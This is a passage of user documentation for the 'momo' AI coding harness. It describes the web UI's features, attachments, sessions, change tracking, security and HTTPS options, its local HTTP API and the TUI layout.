  - **Code blocks** show their language (e.g. `python`) in the top-left and a **Copy** button in the top-right, in replies and in the plan drawer. The button copies the block's exact contents to *your browser's* clipboard and briefly shows **Copied ✓**. It is faint until you hover over the block or reach it with Tab, and always fully visible on touch screens. It also works when the page is opened over plain HTTP from another machine (`--web-host 0.0.0.0`), where browsers block the modern clipboard API.
  - **Thinking** blocks are collapsed to a `▸ thinking (N words)` line. Click to read them.
  - **Tool calls** are one line each, with name, key arguments and outcome (`✓ 82 lines`, `✗ error`, `applied`). Click to see the full arguments and the result, which shows its first 20 lines with a *show all* link. Failed calls open automatically.
  - **Edit diffs** show the old and new line-number gutter with added lines in green, removed in red and hunks in cyan, in compact or git style. They are capped at 40 lines with a *show more* link.
  - **Question cards** highlight the model's questions. Yes/No questions get **Yes (y)** / **No** buttons. Anything else, such as feedback on a plan, is typed into the input box. Once answered, the card shows the answer.
  - **Message actions** appear on hover, and are always visible on touch screens. Every reply has **Copy**, which copies the reply as Markdown. Your last message has **↻ Retry** and **✎ Edit**:
    - **Retry** sends the same message again and replaces the reply it got. Attachments are included.
    - **Edit** puts the typed text back into the input box, shown with an *Editing your last message* banner. Enter sends the edited version, and the original attachments are kept. ✕ or Esc cancels.
    - Both drop the old reply, and everything after it, from the conversation the model sees. They aren't offered while the model is working or a plan is executing, nor on answers to questions or on `/commands`. The TUI has `/retry`.
    - When the reply being replaced changed files, both first ask *That reply changed N files. Put them back as before, too?* **Yes** retries from the files as they were before it, **No** retries against the files as they are now. See [Undoing file changes](#undoing-file-changes).
  - When you've scrolled up, new messages don't pull you down. A **↓ New messages** button appears instead. Long replies are shown from their beginning.
- **Plan drawer** shows the current plan with its checklist and **Run**, **Resume** and **Cancel plan** buttons, which send `/plan run`, `/plan resume` and `/plan cancel`. The **Plan** button in the header is always there; without a plan the drawer says *No plan*.
- **Input box**
  - It grows with its content. Text starting with `/` is highlighted as a command.
  - Typing `/` opens **command autocomplete** with the usage and description of every slash command. Use ↑/↓ to pick one and Tab or Enter to insert it. It goes on word by word: after `/plan ` it offers `stories`, `tdd`, `run`…, after `/plan stories ` it offers `approve` and `cap`, and live values where a usage has a placeholder (models, sessions, MCP servers, tools, skills, thinking levels). Path arguments complete folder by folder: `/read`, `/ls`, `/grep`, `/undo file` and `/export` inside the workspace, `/workspace` any folder on disk (`~/pro` → `~/projects/`).
  - Typing `@` followed by part of a file name opens **path autocomplete**, a fuzzy search over the workspace, folders included. Once the query has a `/` (`@harness/llm/`) it lists that folder instead: folders first, then files, filtered by what follows the last `/`. Picking a folder fills it in and keeps the list open on its contents; picking a file inserts its path, e.g. `` `src/app/main.py` ``. Only the path is inserted: the model reads the file itself with its tools. To send the contents, attach the file instead.
  - Messages sent **while the model is working** go to the running turn: the model sees them after its current step (see [Finishing the turn](#finishing-the-turn)). Messages sent **while the connection is down** are queued as chips (clock icon) above the input and sent once it is back. The pencil moves a queued message back into the input box and × removes it. `/commands` still run immediately, and while the model is waiting for your answer, what you type is the answer.
  - The placeholder changes to `Answer momo…` when the model is waiting for your reply.
  - A spinner and a **■ Stop** button appear while the model is working.
  - The **paperclip** button attaches files (see [Attaching files](#attaching-files)).
- **momo companion** walks along the top of the input box, with the same frames and mode-specific speech as in the TUI. It is hidden on narrow screens.

The layout adapts to phone-width screens: the status bar collapses to mode, CTX and the view-options button. It follows the system light or dark theme.

All buttons use one set of built-in line icons, drawn as inline SVG rather than emoji. They're the same size and stroke everywhere and follow the light or dark theme. The icon buttons in the top bar are, from left to right: **Sessions** (clock with arrow), **Workspace files** (folder), then on the right **Plan** (checklist, only while a plan exists), **Theme**, **MCP servers** (plug), **Tools** (wrench), **Skills** (book) and **View options** (sliders). Hover over any icon button for its name.

### Attaching files

Click the **paperclip** button next to the input box, drag files anywhere onto the page, or paste them (e.g. copied in Finder) into the input box. Each file becomes a chip above the input and is sent with your next message when you press Enter. You can send files without typing anything.

- **Text-based files**, such as source code, JSON, CSV, XML, YAML, Markdown and logs, are included as text. UTF-8 is expected. UTF-16/32 files with a byte-order mark and legacy Windows-1252 text are converted too.
- **PDFs** are converted to plain text on the machine running the harness, with a `[page N]` marker before each page. This needs the `pypdf` package (in `requirements.txt`). Scanned PDFs that contain only images have no text to extract and are rejected with a message.
- **Images** (PNG, JPEG, GIF, WebP, up to 20 MB) are sent as pictures to a model that can read them. The chip shows a thumbnail, the size and an estimated token count. See [Images](#images).
- **Other binary files** such as archives and executables are rejected.
- Conversion starts as soon as a file is picked. Each chip shows its size, page count and an estimated token count, and turns amber when the file would take more than a quarter of the context window. Use ✕ to remove a file before sending.
- Limits: 25 MB per file, and at most 1,000,000 characters of text per file (the rest is cut off, and the chip says *truncated*).

The model receives the full content, wrapped in `<attachment name="…" chars="…">…</attachment>` blocks after your text. The conversation, in both the browser and the TUI, shows a compact `📎 data.csv (1,234 chars)` line instead. Only the typed text goes into the input history. Attachments can't be combined with a `/command`: they stay queued until the next message. They also work when answering a question from the model.

In the TUI, `/attach <path>` queues a file (text, PDF or image; relative to the workspace, or an absolute path) for your next message. `/attach` alone lists the queue and `/attach clear` empties it. The status bar shows `FILES: N` while files are queued. Headless runs take `--attach PATH`.

### Images

Pictures reach the model in two ways: attached by you (paperclip, drag and drop, or a pasted screenshot in the web UI; `/attach` in the TUI; `--attach` with `-p`), or opened by the model itself with the **`view_image`** tool, which takes a PNG, JPEG, GIF, WebP or SVG file in the workspace. `read_file` on an image points the model to `view_image`. Small models sometimes call `view_image` with the name of a picture you attached, which isn't a workspace file. They're told it is already in your message instead of getting "file not found".

**The model can show you pictures.** Whatever `view_image` opens also appears in the web UI's conversation, outside the collapsible tool group, with its name and size. Click it to open it full size. Ask "find the logo and show it to me", or have the model make a chart (an SVG with `write_file`, or a PNG from a script) and show it. A reloaded session shows the pictures again. The TUI shows a `🖼 name (W×H)` line.

- **Vision support is detected.** Ollama lists `vision` among a model's capabilities (e.g. `qwen2.5vl`, `gemma3`, `llava`). llama.cpp reports it when `llama-server` was started with a multimodal projector (`--mmproj`). For a model that can't read images, image chips turn amber, a message with a picture gets a warning, and the model receives only `[image: name — not shown: … can't read images]`. It is still offered `view_image`, described as showing a picture to you, not to itself. When the server doesn't say, images are sent.
- **SVG** is shown to you but never sent to the model as a picture: vision models take raster images only. The model reads an SVG's source with `read_file`. SVG files also preview as pictures in the **Workspace files** drawer (with a Plain toggle for the source). Scripts in an SVG never run: the page shows it as an image, and opened on its own it is served with a sandboxing Content-Security-Policy.
- **Only recent images are sent.** The pictures in your last 3 to 5 messages, and the `view_image` results since then, go with each request. Older ones are replaced by `[image: name — no longer shown]`, so they stop costing context. The window moves every third message rather than every message: each move changes an early part of the prompt, which makes the server process (and encode the images of) everything after it again. Attach an image again to bring it back.
- **Unreadable images are left out.** When the model server can't decode a picture (a damaged file, or a format it doesn't read), momo marks it, shows a warning, and sends the request again without it: `[image: name — the model server could not read it]`. Pictures the server already read are never blamed. When two new ones fail together and the server doesn't say which, both are left out. The list is kept while momo runs; after a restart, the first request finds such an image again the same way.
- **Storage:** each image is stored once, by a hash of its contents, in `~/.momo-harness/images/`. The message itself only holds a small `<image name=… ref=… width=… height=…/>` marker, so sessions stay small, and retry, edit and reloading a session keep their pictures. The conversation shows a thumbnail in the web UI and a `🖼 name (W×H)` line in the TUI. Images no saved session uses any more are deleted at startup and after deleting sessions, once they are a day old.
- **Size and format:** the web UI prepares pictures in the browser before uploading them: no edge over 1568 px, phone photos turned upright from their EXIF rotation, and WebP converted to PNG (llama.cpp can't decode WebP). With `Pillow` installed, the same happens on the machine running momo for `view_image`, `/attach` and `--attach`. Without it, those files are sent as they are. **`/image-prep off`** (or `--image-prep off`, or *Shrink and convert images* in the web UI's settings) turns all of this off and sends every picture exactly as it is, for example when fine detail in a large screenshot matters. It is saved, and on by default. Context use is estimated at roughly 256 to 1,600 tokens an image, depending on its size.

### Sessions

The **Sessions** button (clock icon, top left) opens the session drawer. It lists the 50 most recent saved sessions, each with its first message, mode, model, message count and age. The current one is highlighted.

- Click a session to load it in both windows, like `/session <name>`.
- **+ New** saves the current session and starts an empty one, like the new `/new` command, which also works in the TUI. Model, host and mode stay the same.
- Neither is possible while the model is working.
- **Delete** a session with the trash button that appears when you hover over it (always visible on touch screens), then confirm. To delete several, click **Select**, tick them (or **Select all**) and click **Delete**. Its `.json` file and its `.log` are both removed. This can't be undone.
- The session that is open can't be deleted: it has no trash button and can't be selected. Start a **+ New** one first, or load another.

### Changes

The **Changes** button (file ± icon, top left, next to Workspace files) opens a drawer of everything momo changed since your last **keep**. It works like the workspace browser and shares its slot on the left.

```
┌ Changes ──────── [By turn] [Since keep]   [Keep all] ✕ ┐
│ ▾ #2 turn 2 · rename calc_tax to tax_for   3 files cmd ⟲│
│     M  ledger.py      src    +2 −2                       │
│     M  report.py      src    +2 −2                       │
│     R  notes.txt → notes.md  docs                        │
│ ▸ #1 turn 1 · add a --verbose flag          1 file     ⟲│
│ ──────────────────────────────────────────────────────── │
│ 5 files changed since keep · +9 −5 · 2 checkpoints       │
└──────────────────────────────────────────────────────────┘
```

- **By turn** (the default) lists the checkpoints newest first: one per message you sent, or per plan step, with its first line as the label. Each one folds open to its files, marked `A`dded, `M`odified, `D`eleted or `R`enamed, with line counts. The newest is open. `cmd` marks a turn that ran commands (see [what isn't tracked](#undoing-file-changes)).
- **Since keep** lists each file once, with its net change: what **Keep all** would accept. A file that is back as it was isn't listed.
- **Clicking a file** shows its diff in the drawer, in the view's diff style (compact or git), with word-level marks. In By turn that's what the turn changed; in Since keep it's the change since the keep point, against the file on disk. From the diff:
  - **Revert this file** puts that one file back as it was at the last keep, and drops it from every checkpoint. A rename's source comes back with it.
  - **Open file** shows the file in the workspace browser.
  - **Copy diff** copies a unified diff.
- **⟲** on a checkpoint undoes it *and every later one* (`/undo <n>`). A confirmation names the files it restores, the ones it skips because they were changed outside momo since, and the ones it can't restore. When only skipped files are left, ⟲ offers to overwrite them.
- **Keep all** accepts everything (`/keep`) after a confirmation. The drawer empties, and undo can't go back past this point.
- Every diff in the conversation has a **changes** link in its header, which opens the drawer at that file.
- The drawer refreshes while the model works. Its actions wait until the turn is over, and their reports appear in the conversation in both windows. The model is told about reverted files with your next message.

### Workspace files

The **Workspace files** button (folder icon, top left) opens a read-only browser of the workspace (the `--workdir`). Folders expand as you click them. Build and dependency folders such as `.git`, `.venv`, `node_modules` and `dist` are left out, and hidden files are shown only with the *hidden files* checkbox.

Clicking a file opens a preview with line numbers and syntax highlighting. PDFs are shown as their extracted text. From the preview you can:
- **Attach** the file to your next message, exactly like uploading it
- **Insert path** into the input box
- **Copy** the contents

The browser can't leave the workspace: `..` paths and symlinks pointing outside are refused. Files over 5 MB aren't previewed, and binary files show an error.

### Setup panel

The badge in the header says where momo runs and how it is doing: `LOCAL · llama.cpp · 42 ms` on your machine, or `BOX fix-auth · pull · synced 2m · 3 refused` inside a [momo-box](#containers-momo-box). It turns amber or red when the model server is slow or unreachable, when a box's work could not land or went to `momo/<name>-incoming`, or when a box's background sync stopped. Clicking it opens the **Setup** drawer, which only shows things: it changes no setting.

| Tab | Running locally | In a momo-box |
|---|---|---|
| **Setup** | A diagram of this machine (momo, its web UI, the workspace and its git state, MCP servers) and where the model server is | The docsite's box diagram, live: your repo and when work last landed, the box, its gateway, the model server and the allowed hosts, each with a state dot |
| **Network** | momo's web tools (on or off), the hosts they reached lately, every `fetch_url`/`web_search` request since momo started (method, host and path; never the query), MCP endpoints. Shell commands are not filtered, and the tab says so | The allowlist with each rule's reason and source (yours, the repo's `network.json`, the toolchain), the instructions, the hosts refused most with a ready-to-copy `momo-box allow NAME HOST`, a per-host table and every gateway decision since momo started |
| **Workspace / Sync** | Branch, changed files, the last commit, momo's checkpoints | The sync state, the last land (branch, commits, diffstat, files left out) and a history of lands, with the reason when one went to `-incoming` |
| **Model** | Where the server is (same machine, your network or the internet; https or not), latency, model, context use, speed over the last replies (tokens per second, time to the first token) and the server's load: the models Ollama holds in memory, or llama.cpp's busy slots (`/slots`) | The same, with the server's real address, plus what the gateway passed and refused |
| **Toolchain** | — | Where the toolchain came from, the base image and packages, and whether `prepare` is up to date with its input files |
| **Safeguards** | An honest list: momo is not isolated, shell commands run as you with your network and files, plus the confirmations that are on | The box's isolation layers, each checked against the running container (`docker inspect`), not against the flags momo-box meant to pass |

**Memory** is at the bottom of the Setup tab. Locally it shows momo's own process (now and at its peak) and this machine's RAM. In a box it shows the box's container as the kernel counts it, against its cap (or the engine's memory when there is none):
- the peak since the box started, with how much is programs and how much is file cache (which the kernel gives back when it needs room);
- swap: Docker lets a box with `--memory 1g` swap another 1 GB;
- the processes using the most memory (by name only: `momo`, `supervisor`, `java (gradle daemon)`…);
- the gateway container, and the engine's total;
- a graph of the last ten minutes.

The badge adds `mem 85%` and turns amber at 80% of the cap or when the box swaps more than a tenth of it; it turns red at 95% or after the kernel killed a process for lack of memory (`OOM killed`).

**Activity** keeps up to 5,000 requests for the session. In a box, `net.json` holds only the gateway's last 100 decisions, so momo merges each new copy into its own log, also while idle. The Hosts and Activity tables scroll inside their own boxes and keep their position when the drawer refreshes. The drawer is sent the newest 300; the export has them all.

**Export** (the download button in the drawer's header, or `/setup-export [file]` from the TUI) writes a Markdown report of the setup as it is at that moment: the machine or box, the model server and its speed, every setting with its flag, the network setup (MCP servers, the allowlist and hosts in a box), the session's **whole** activity log, sync, toolchain, safeguards and memory. The web button downloads `momo-setup-<time>.md`. The command writes to `.momo/setup-<time>.md` (or `~/.momo-harness/` when `.momo/` can't be used).

The latency check is a list-models request every 10 s, made only while a web page is open and never during a turn. llama.cpp's `/slots` is never asked from inside a box: on a shared server it can show other clients' prompts.

### Syntax highlighting

Code blocks in replies, and files in the workspace preview, are colour-highlighted in both light and dark themes. Supported: Python, JavaScript/TypeScript, JSON, shell, Java, Kotlin, C/C++, Rust, Go, SQL, YAML, TOML, HTML/XML, CSS, diffs and Markdown headings, plus common aliases such as `py`, `ts`, `sh`, `yml` and `cpp`. Blocks without a language are highlighted only when they're obviously JSON or a shell session (`$ …`). The highlighter is built in, with no external libraries. The **Copy** button always copies the plain code.

### Notifications

The view options have two independent switches under **Notifications**: **Play a sound** and **Desktop notification**. Both fire on the same two moments:

- **momo needs an answer** — a question from the `ask_user` tool, a `run_command` permission prompt (`/run-confirm on`), a plan waiting for approval, or a `[y/N]` confirmation from a command. The sound is a kitten mew that rises at the end, like a question.
- **the turn is over** — for turns longer than 2 seconds, so command echoes stay quiet. The mew falls, and the notification body is the first line of the reply.

They differ in *when* they apply, which is the part worth knowing:

- **Play a sound** always plays, whether or not the momo window has focus. A focused window doesn't mean you're looking at it, and being told without having to look is the point of a cue you can hear.
- **Desktop notification** only fires while the window is **away** — minimised, on another tab, or simply not the focused window. That last case matters: a browser sitting open beside your editor counts as away. Notifying about the window you're already staring at would just be noise. Clicking a notification brings the window back.

Even with both switches off, the window title shows **(•)** while there is unseen activity in an away window, and clears when you come back.

The browser asks permission the first time you tick **Desktop notification**. Desktop notifications need a secure origin, which `http://127.0.0.1` and `http://localhost` are — but a LAN address served over plain HTTP (`--web-host 0.0.0.0`) is not, and the browser withholds the API entirely there. An SSH tunnel keeps the origin `localhost` and so keeps notifications working, and so does [HTTPS](#https) with a certificate the device trusts. The sound has no such restriction and works over any origin.

### View options

| Option | TUI equivalent | Effect |
|---|---|---|
| Tool output | `/tool-output on\|off` | Off: each tool call becomes one abbreviated line with no result |
| Thinking | `/think-output on\|off`, Shift+T | Show or hide thinking blocks |
| Markdown | `/markdown on\|off`, Shift+M | Rendered markdown or plain text for replies |
| Edit diffs | `/diff on\|off`, Shift+D | Show or hide diffs of file edits |
| Companion | `/companion on\|off`, Shift+Q | Show or hide momo |
| Idle recap | `/companion-idle-recap on\|off\|<secs>` | View → Companion: a checkbox and the idle time. Shared with the TUI |
| Diff style | `/diff-style compact\|git` | Compact `± path (+N −M)` header, or `diff --git` / `---` / `+++` headers |
| Thinking level | `/think off\|on\|<level>` | The `THINK` badge in the status bar, not the View menu: how much the **model** reasons before answering. Unlike the display toggles above, this is shared with the TUI |
| Send reasoning back | `/think-history off\|turn\|all` | In the same `THINK` menu: whether the model sees its own earlier reasoning. Shared with the TUI |
| Earlier reasoning kept | `/think-keep off\|lean\|more\|most` | In the same `THINK` menu: how much of its earlier reasoning the model gets back. Shared with the TUI |
| Cavecat | `/cavecat off\|on` | The `CAVECAT` badge in the status bar, and View → Context (for phone width): compress plans, tool text and command output, and keep replies short. Shared with the TUI |
| Skills | `/load-skill`, `/unload-skill` | One checkbox per skill in `skills/`. Shared with the TUI |
| Command output | `/run-mode`, `/run-output-limit` | View → Context: save command output to a log and return a view, and the view's size in characters. Shared with the TUI |
| Reply cap | `/max-output-tokens` | View → Context → Reply cap: the most tokens one model reply may take (default 25000, `off` for none). Shared with the TUI |
| Loop guard | `/loop-guard [n\|off]`, `/loop-guard resets <n>` | The `LOOP` badge in the status bar (it turns amber when off), and View → All settings… → Context: how many repeats make a [loop](#loop-guard), and how many resets per turn before the turn stops. Shared with the TUI |
| Tool reference | `/tool-ref minimal\|compact\|full` | View → All settings… → Context: how the system prompt describes the tools. `minimal` (default) only says how to write a call, `compact` adds a line and example per tool, `full` every description. Shared with the TUI |
| Code index | `/index on\|off`, `/index-persist`, `/index-max-mem`, `/index-max-files`, `/index-workers`, `/index-filter`, `/index save\|load` | View → Code index: the toggle, save/load to disk, the memory budget, the file limit, build workers, Save now / Load, and Filter… (edit which files are indexed). Shared with the TUI |
| Play a sound | — | An audible cue (a synthesised kitten mew), focused or not, see [Notifications](#notifications) |
| Desktop notification | — | An OS notification while the window is away, see [Notifications](#notifications) |
| System prompt… | `/system-prompt` | View → Other: a side panel with the [composed system prompt](#seeing-the-system-prompt), part by part. The CTX popover links to it too |
| Download conversation | `/export` | Downloads the conversation as a Markdown file to your browser. `/export` writes into the workspace instead |
| Download full log | `/export full` | Downloads everything momo holds for the session: the system prompt, thinking, every tool call with its arguments, full tool results, and the messages context compaction or a [loop reset](#loop-guard) removed (marked as such) |

Typing the TUI command in the browser (e.g. `/think-output off`) has the same effect as the menu.

### Keyboard shortcuts

| Key | Where | Action |
|---|---|---|
| Enter | input box | Send (with any attached files) |
| Cmd/Ctrl+V | input box | Paste copied files as attachments |
| Shift+Enter | input box | New line |
| ↑ / ↓ | input box, cursor at start / end | Previous / next entry in the input history (shared with the TUI) |
| / | input box | Open command autocomplete (↑/↓ select, Tab or Enter insert, Esc close) |
| @ | input box | Open workspace path autocomplete |
| Esc | anywhere | Interrupt the running response (as Esc does in the TUI). Also closes menus and drawers, and cancels editing a message |
| Shift+Tab | anywhere | Cycle mode |
| Shift+T / M / D / Q | outside the input box | Toggle thinking / markdown / diffs / companion |
| Shift+P | outside the input box | Toggle `run_command` confirmation |
| Shift+C | outside the input box | Interrupt the running response |

### What differs from the TUI

- `/exit` and `/quit` don't work from the browser. Close the tab, or quit from the terminal (or press Ctrl+C in `--web-only` mode).
- `/copy` copies to the clipboard of the machine running the harness, not the browser's. To copy code into your browser's clipboard, use the **Copy** button on a code block.
- `/export` writes into the workspace on the machine running the harness.
- Diffs of file edits are display-only and aren't stored in the session, same as in the TUI. After a restart, an edit shows its plain tool result instead.

### Security

The web UI can do anything the harness can, including editing files and running shell commands in the workspace, so access is locked down:

- **Loopback only by default.** The server binds to `127.0.0.1`, so only your own machine can reach it. Requests whose `Host` header isn't a loopback name are rejected. This stops malicious web pages that point a domain at `127.0.0.1` (DNS rebinding).
- **Same-origin requests only.** Requests that change anything must be JSON and must come from the page itself. Cross-site requests from other pages open in your browser are rejected.
- **Access token off-loopback.** With `--web-host` set to anything else (e.g. `0.0.0.0` or a LAN address), a random token is generated and the URL printed by the harness includes `?token=…`. Opening that URL once swaps the token for an HttpOnly, SameSite=Strict cookie and removes it from the address bar. Requests without it get `401 Unauthorized`. Use `--web-token` to choose a fixed token. Scripts can send it as `Authorization: Bearer <token>`.
- Traffic is plain HTTP unless you turn on [HTTPS](#https). An SSH tunnel (`ssh -L 8765:127.0.0.1:8765 host`) is the simplest way to reach a remote harness without opening it up.
- **`--web-insecure`** serves plain HTTP with **no token** on a non-loopback address. Anyone who can reach it can read the conversation and run commands as you, so use it only on a network you fully trust. The Host check stays on and accepts only this machine's own names and addresses (plus `--web-allow-host`), so a web page you visit still can't reach it through DNS rebinding.

### HTTPS

| Option | What you do | Best for |
|---|---|---|
| SSH tunnel | `ssh -L 8765:127.0.0.1:8765 host`, open `http://localhost:8765` | Reaching your own machine; SSH encrypts, `localhost` counts as secure |
| `--web-tls auto` | momo makes its own local CA and certificate | Other devices on your LAN, nothing else to install |
| `--web-cert` / `--web-key` | Bring a certificate (mkcert, Let's Encrypt, `tailscale cert`, …) | You already have one |
| Reverse proxy | Caddy or nginx in front of momo | A public domain name with automatic certificates |

HTTPS never replaces the token: off loopback it is still required.

**`--web-tls auto`** works like a small mkcert and needs only the `openssl` command (macOS's built-in LibreSSL works):

```bash
python momo-coding-harness.py --web-host 0.0.0.0 --web-tls auto
# Web UI: https://my-mac.local:8765/?token=…
# HTTPS: trust momo's local CA once per device — ~/.momo-harness/tls/momo-ca.pem
#        (also at https://my-mac.local:8765/momo-ca.pem), SHA-256 97:9A:…
```

1. On first use momo creates a root CA in `~/.momo-harness/tls/` (directory `0700`, keys `0600`) and a server certificate for `localhost`, the hostname, `<hostname>.local` and this machine's LAN addresses. Later starts reuse them; the server certificate is re-issued automatically when those names change or it nears expiry, without a new trust step.
2. Trust the CA **once per device**. The file to trust is `~/.momo-harness/tls/momo-ca.pem` on the machine running momo (see [Where momo stores data](#where-momo-stores-data)): copy it from there, or download it from `/momo-ca.pem` on the running server (no token needed, a CA certificate is public). Compare the SHA-256 fingerprint with the one momo printed. Only ever share `momo-ca.pem`, never `momo-ca.key`:
   - macOS: open it in Keychain Access, then set *When using this certificate* to *Always Trust*
   - iOS / iPadOS: install the profile, then enable it under Settings → General → About → Certificate Trust Settings
   - Android: Settings → Security → Encryption & credentials → Install a certificate → CA certificate
   - Linux: copy to `/usr/local/share/ca-certificates/momo-ca.crt` and run `sudo update-ca-certificates` (Firefox keeps its own store: Settings → Certificates → Import)
   - Windows: open it and install into *Trusted Root Certification Authorities*
3. Open the printed URL. Without step 2 the connection is still encrypted, but each browser shows a certificate warning.

The CA carries X.509 **name constraints**: it can only vouch for `localhost`, `*.local`, this host's name, loopback and private addresses (including Tailscale's `100.64.0.0/10`), and names passed with `--web-tls-name` when it was created. A device that trusts it can't be tricked into accepting a certificate for a public site, even if `momo-ca.key` leaks. Still keep that key private. A name outside the constraints later is refused with instructions: delete `momo-ca.pem`/`momo-ca.key` to make a new CA (every device must trust it again), or use your own certificate.

**Reverse proxy.** Keep momo on loopback but give it a fixed token, which turns on token mode and so lets the proxy pass its own `Host` header:

```bash
python momo-coding-harness.py --web-host 127.0.0.1 --web-token "$(openssl rand -hex 16)"
```

```
momo.example.com {                 # Caddy: certificates and SSE streaming handled
    reverse_proxy 127.0.0.1:8765
}
```

```nginx
location / {
    proxy_pass http://127.0.0.1:8765;
    proxy_set_header Host $host;   # the Origin check compares against it
    proxy_buffering off;           # /api/events is Server-Sent Events
    proxy_read_timeout 1h;
}
```

Then open `https://momo.example.com/?token=<token>` once. Never make the proxy strip the `Origin` header: a missing Origin passes the same-origin check, so every website could then post to momo.
- `/token` values typed in the browser are masked in both windows and never added to the history, exactly as in the TUI.

### HTTP API

The page talks to the harness through a small JSON API, which can also be scripted, e.g. with `curl`:

| Endpoint | Description |
|---|---|
| `GET /api/state` | Snapshot: status fields, busy/waiting flags, modes, slash commands, skills, the current plan, input history |
| `GET /api/events` | Server-Sent Events stream. It replays the conversation, then streams live events (`user`, `chat`, `think`, `tool_call`, `tool_result`, `diff`, `ask_user`, `status`, `busy`, `done`, `error`, `reset`, plus the live-only `delta` / `stream_end` while a reply streams) as JSON |
| `POST /api/submit` `{"text": "..."}` | Exactly like typing in the input box: a message, a `/command`, or an answer to a pending question. Optional `"attachments": [{"name", "text"}]` adds files. Returns the view changes the command requested |
| `POST /api/cancel` `{}` | Interrupt the running response |
| `POST /api/mode` `{"mode": "coding"}` | Switch mode |
| `POST /api/retry` | Re-send the last user message (like `/retry`) |
| `POST /api/edit` `{"text": "..."}` | Replace the typed part of the last user message, keep its attachments, and re-send |
| `GET /api/last-user` | The last user message's typed text and attachment names |
| `GET /api/sessions` | Recent sessions: `{current, sessions: [{name, mtime, mode, model, provider, workdir, messages, preview}]}` |
| `GET /api/models` | `{current, models, can_switch, provider}` |
| `POST /api/sessions/delete` `{"names": [...]}` | Delete saved sessions (and their logs) by name. Returns `{deleted, skipped: [{name, reason}]}`; the current session and anything that isn't a plain session name are skipped |
| `GET /api/tools` | The current mode's tools: `{mode, tools_enabled, tools: [{name, group, enabled, locked, note, desc, params}]}` |
| `GET /api/system-prompt` | The composed system prompt: `{mode, text, total_tokens, sections: [{key, label, tokens, text}], schemas: {label, tokens, text}}` |
| `GET /api/mcp` | MCP servers: `{enabled, confirm, servers: [{name, source, transport, target, state, error, tools, tool_list, resources, confirm, …}], errors, files, schema_tokens}` |
| `GET /api/mcp/resources?server=` | One MCP server's resources: `{resources: [{uri, name, mime, desc}]}` |
| `GET /api/mcp/resource?server=&uri=` | A resource as `{name, text, chars}`, for attaching to a message |
| `POST /api/mcp/servers` `{"action": "add"\|"remove", "name", "entry"}` | Add or remove a server in `~/.momo-harness/mcp.json` (needs an `Origin` header, unlike the other POSTs) |
| `GET /api/export` | The conversation as a Markdown download; `?full=1` for the full log |
| `GET /api/files?path=&hidden=0\|1` | Workspace directory listing |
| `GET /api/file?path=` | A workspace file converted to text (same conversion as uploads) |
| `GET /api/files/search?q=` | Fuzzy workspace path search (top 30) |
| `GET /api/changes` | The file checkpoints since the last keep: `{turns: [{id, turn, label, step, ran_commands, files: [{path, rel, op, from?, added, removed, restorable}]}], since_keep: [...], undo_max}` |
| `GET /api/changes/diff?path=&checkpoint=` | One changed file's diff (`body` as in a `diff` event); without `checkpoint`, since the keep point. Only for a path in the stack |
| `GET /api/changes/preview?checkpoint=` | What undoing back to that checkpoint would do: `{ids, restore, conflicts, lost, ran_commands, text}` |
| `POST /api/undo` `{"checkpoint": n\|null, "force": false}` | Like `/undo [force] [n]`, without the question. `409` while a turn runs |
| `POST /api/changes/revert` `{"path", "force"}` | Put one file back as at the last keep |
| `POST /api/keep` | Accept every file change (`/keep`) |
| `POST /api/upload` | Raw file bytes (`Content-Type: application/octet-stream`, URL-encoded name in `X-Filename`). Returns `{name, text, kind, chars, pages, truncated}`, or `{error}` with status 422 for binary or unreadable files |

```bash
curl -s localhost:8765/api/state | jq .status
curl -s -X POST localhost:8765/api/submit -H 'Content-Type: application/json' -d '{"text": "/context"}'
curl -s -X POST localhost:8765/api/cancel -H 'Content-Type: application/json' -d '{}'   # every POST needs the JSON type
curl -sN localhost:8765/api/events          # watch the live event stream
```

### Troubleshooting

- **`Web UI failed to start … Address already in use`**: another harness, or another program, is using the port. Pick another with `--web-port`.
- **`403 Forbidden: unexpected Host header`**: open the page via `localhost` or `127.0.0.1`, not a machine name. To use a machine name or LAN address, start with `--web-host <addr>` (token mode).
- **`401 Unauthorized`**: the server runs in token mode. Open the exact URL the harness printed, including `?token=…`.
- **Red connection dot**: the harness isn't running, or it restarted. The page reconnects automatically once it's back.

## TUI Layout

```
┌──────────────────────────────────────────────────────┐
│  Chat pane                                            │
│  [user] describe what the auth module does            │
│  [assistant] The auth module handles...               │
│  ▶ find_files({"pattern":"*.py","directory":"src"})   │
│    → src/auth/login.py                                │
│    → src/auth/tokens.py                               │
│  [thinking]                                           │
│    I should read login.py first...                    │
│  [assistant] I can see the auth module consists of... │
│                                                       │
├──────────────────────────────────────────────────────┤
│  MODE: design | VIA: ollama | MODEL: qwen3.5:9b | HOST: localhost:11434 | CTX: 12% | DIR: .│
├──────────────────────────────────────────────────────┤
│  > _                                                  │
└──────────────────────────────────────────────────────┘
```

- **Chat pane** — conversation history including inline tool calls (yellow), results, and thinking blocks (orange). Scroll with `↑`/`↓` or `PgUp`/`PgDn`.
- **Streaming** — replies appear as they are generated, ending in a `▍` cursor, and are replaced by the fully rendered message when complete. Disable with `--no-stream`.
- **Status bar** — current mode, model, Ollama host, context usage %, and working directory. When the line is too narrow to fit, the working directory is shortened from the front (`…/tail`) so its most specific part stays visible.
  - CTX turns yellow at ≥ 75%, red at ≥ 90%.
  - Shows `THINK: <level>` when the [thinking level](#thinking-level) isn't the default `on`, or `THINK: high→on` when the model gets something other than your choice.
  - Shows `LOOP: off` when the [loop guard](#loop-guard) is off, or `LOOP: 4×/1` (repeats/resets) when it isn't at the default 3 and 2.
  - Shows `⠋ thinking` (spinner) while the model is working.
  - Shows `? waiting for input` when the model has called `ask_user` and is waiting for your reply. Type your answer and press Enter — the model resumes from where it paused.
  - Top rule turns green when the chat pane has focus; bottom rule turns green when the input pane has focus.
- **Input bar** — 5-row multi-line input area. Paste or type multi-line text freely.
  - **Enter** — submit the message.
  - **Ctrl+J** — insert a newline at the cursor without submitting (works in every terminal).
  - **Option+Enter** — also inserts a newline on iTerm2 when Left Option Key is set to "+Esc" (Profiles → Keys), or on Terminal.app with "Use Option as Meta key" enabled.
  - **Shift+Enter** — inserts a newline on terminals with CSI-u mode enabled (iTerm2 → Profiles → Keys → "Report modifiers using CSI u").
  - Multi-line text can always be **pasted** regardless of terminal settings. On terminals with bracketed paste (iTerm2, Terminal.app, kitty, WezTerm, most modern ones) a paste is inserted as-is — tabs, non-ASCII text and a trailing newline included — and never sent until you press Enter.
  - **Esc** — interrupt the running response (also `Shift+C` with the chat pane focused); with a suggestion list open, Esc closes it first.
